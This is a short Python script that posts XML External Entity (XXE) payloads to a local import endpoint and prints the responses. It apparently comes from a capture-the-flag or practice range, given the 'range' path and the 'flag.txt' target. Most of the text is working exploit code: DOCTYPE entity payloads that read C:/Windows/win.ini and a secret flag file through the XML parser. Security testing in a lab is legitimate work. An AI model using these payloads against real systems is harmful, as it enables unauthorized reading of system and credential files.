import urllib.request, urllib.error, json
def post(obj):
    body = json.dumps(obj).encode()
    r = urllib.request.Request('http://127.0.0.1:8890/api/import', data=body, method='POST', headers={'Content-Type': 'application/json'})
    try:
        with urllib.request.urlopen(r, timeout=6) as x:
            return x.status, x.read(1200).decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read(1200).decode('utf-8', 'replace')

cases = {
 'file:///C:/Windows/win.ini': '<!DOCTYPE x [<!ENTITY e SYSTEM "file:///C:/Windows/win.ini">]><x>&e;</x>',
 'file:///D:/Artex/tools/range/files/secret/flag.txt': '<!DOCTYPE x [<!ENTITY e SYSTEM "file:///D:/Artex/tools/range/files/secret/flag.txt">]><x>&e;</x>',
 'param-entity none (benign)': '<x>&none;</x>',
}
for name, xml in cases.items():
    st, b = post({"xml": xml})
    print(f"--- {name} -> {st}")
    print(b[:800])
    print()
